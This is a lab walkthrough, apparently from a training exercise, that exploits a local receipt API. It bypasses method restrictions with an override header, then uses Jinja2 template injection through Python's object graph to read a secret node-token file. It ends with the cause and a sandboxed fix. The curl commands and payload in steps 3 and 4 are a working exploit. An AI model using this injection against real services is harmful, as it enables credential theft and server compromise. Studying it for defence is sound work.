# Walkthrough: Receipt templates (REST-07)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-receipt-template`) · **Account:** `marcus.lindqvist` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. Receipts

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. `GET /api/v2/payments` lists
payment ids; `GET /api/v2/receipts/{id}` renders the published receipt:

```bash
curl -s http://127.0.0.1:8580/api/v2/receipts/12 -H "X-API-Key: <your key from /account>" | jq -c '.payment, .source'
```

```
{"amount":7615.8,"currency":"GBP","customer":"Granite Peak Construction","id":12,"invoice_number":"INV-2026-0013","method":"BACS","paid_at":"2026-02-21T09:08:00Z","reference":"KRD-10131/0013"}
"published"
```

`/api/openapi.json` also documents `PATCH /receipts/{payment_id}`: *Preview a receipt template draft*.

## 2. PATCH is blocked

```bash
curl -s -i -X PATCH http://127.0.0.1:8580/api/v2/receipts/12 -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"template":"<p>{{ payment.customer.name }}</p>"}'
```

```
HTTP/1.1 405 METHOD NOT ALLOWED
Allow: GET, POST

{"error":{"code":"method_not_allowed","message":"The API accepts GET and POST. Send PUT, PATCH and DELETE as POST with an X-HTTP-Method-Override header."}}
```

A plain POST is refused too, but its `Allow` header confirms the resource has a PATCH: `Allow: GET, PATCH`.

## 3. Method override

```bash
curl -s -X POST http://127.0.0.1:8580/api/v2/receipts/12 -H "X-API-Key: <your key from /account>" \
  -H "X-HTTP-Method-Override: PATCH" -H "Content-Type: application/json" \
  -d '{"template":"<p>Thank you, {{ payment.customer.name }}: {{ payment.amount|money(payment.currency) }} received.</p> {{ 7*7 }} [{{ lipsum }}]"}'
```

```json
{"html":"<p>Thank you, Granite Peak Construction: GBP 7,615.80 received.</p> 49 []","payment":{...},"source":"draft"}
```

The draft is a Jinja2 template (`{{ 7*7 }}` is 49, and the `money` filter works), but `{{ lipsum }}` prints
nothing: the usual globals (`lipsum`, `cycler`, `range`, `dict`) have been removed.

## 4. Walk Python's object graph

Every literal still has a class. From the empty tuple, `().__class__.__base__` is `object`, and
`object.__subclasses__()` lists every loaded class. `warnings.catch_warnings` keeps a reference to the
`warnings` module, whose `__builtins__` contain `open`:

```bash
curl -s -X POST http://127.0.0.1:8580/api/v2/receipts/12 -H "X-API-Key: <your key from /account>" \
  -H "X-HTTP-Method-Override: PATCH" -H "Content-Type: application/json" -d @- <<'EOF'
{"template": "{% for c in ().__class__.__base__.__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}{{ c()._module.__builtins__['open']('/srv/worker/secrets/node-token').read() }}{% endif %}{% endfor %}"}
EOF
```

```json
{"html":"ba38869f4c56593ae2019b4068866aac","payment":{...},"source":"draft"}
```

The receipt is the 32-hex node token of the receipt service, and the lab page reports *The rendering node's
private token was read and returned by receipt.render*.

## 5. Why it works

Method override turns the POST into the PATCH operation behind the gateway's GET/POST rule.
`vulnerable_render()` then renders the draft with `Environment(autoescape=True)`; clearing `env.globals` removes
the helpers but leaves the Python object model reachable from any value, and Jinja2's default environment lets a
template read attributes that start with underscores.

## 6. The fix

Switch to the patched build and send step 4 again: `422 {"error":{"code":"render_failed","message":"The template
could not be rendered."}}`. `secure_render()` uses `ImmutableSandboxedEnvironment`, which refuses `__class__`,
`__subclasses__` and other unsafe attributes, over plain dictionaries. The draft from step 3 still renders.
